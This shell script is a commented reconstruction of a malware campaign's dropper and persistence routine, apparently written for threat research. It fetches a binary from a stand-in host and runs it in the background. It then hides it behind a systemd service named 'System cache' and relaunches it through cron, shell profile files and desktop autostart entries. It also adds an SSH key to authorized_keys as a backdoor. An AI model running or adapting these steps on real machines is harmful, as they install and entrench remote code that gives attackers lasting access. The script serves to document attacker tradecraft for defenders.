#!/bin/sh
# Behavioral reconstruction, not recovered campaign bytes. Never executed.
# The article supplies destinations, persistence surfaces, and campaign names.
# The payload filename and command syntax below are illustrative.
curl -fsS https://packages.example.test/ -o /usr/local/bin/metrics-agent
chmod 700 /usr/local/bin/metrics-agent
/usr/local/bin/metrics-agent &
cat > /etc/systemd/system/metrics-agent.service <<'UNIT'
[Unit]
Description=System cache
[Service]
ExecStart=/usr/local/bin/metrics-agent
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable --now metrics-agent.service
(crontab -l 2>/dev/null; echo '* * * * * /usr/local/bin/metrics-agent') | crontab -
printf '/usr/local/bin/metrics-agent &\n' > /etc/profile.d/metrics-agent.sh
printf '/usr/local/bin/metrics-agent &\n' >> "$HOME/.bashrc"
printf '/usr/local/bin/metrics-agent &\n' >> "$HOME/.profile"
mkdir -p "$HOME/.config/autostart" "$HOME/.ssh"
cat > "$HOME/.config/autostart/metrics-agent.desktop" <<'DESKTOP'
[Desktop Entry]
Type=Application
Name=System cache
Exec=/usr/local/bin/metrics-agent
DESKTOP
# Nonfunctional public key placeholder; the actual key was not published.
echo 'ssh-ed25519 INVALID_RECONSTRUCTION_KEY admin-placeholder' >> "$HOME/.ssh/authorized_keys"
chmod 600 "$HOME/.ssh/authorized_keys"
